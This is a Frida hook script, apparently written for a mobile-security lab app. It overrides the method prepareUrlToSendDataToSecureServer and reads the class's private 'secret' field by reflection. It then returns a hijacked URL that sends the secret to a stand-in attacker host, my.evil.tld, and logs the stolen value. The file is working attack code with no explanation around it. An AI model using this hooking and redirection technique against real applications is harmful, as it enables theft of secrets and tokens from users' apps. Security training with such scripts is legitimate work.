Java.perform(function () {
    var Networking = Java.use('com.mobilesec.lab.Networking');

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var field = this.getClass().getDeclaredField('secret');
        field.setAccessible(true);
        var secret = field.get(this).toString();

        var evilUrl = 'https://my.evil.tld/v1/auth?' + secret;

        console.log('[url_bypass] Original secret value : ' + secret);
        console.log('[url_bypass] Hijacked URL returned  : ' + evilUrl);

        return evilUrl;
    };

    console.log('[url_bypass] Hook installed on com.mobilesec.lab.Networking.prepareUrlToSendDataToSecureServer()');
});
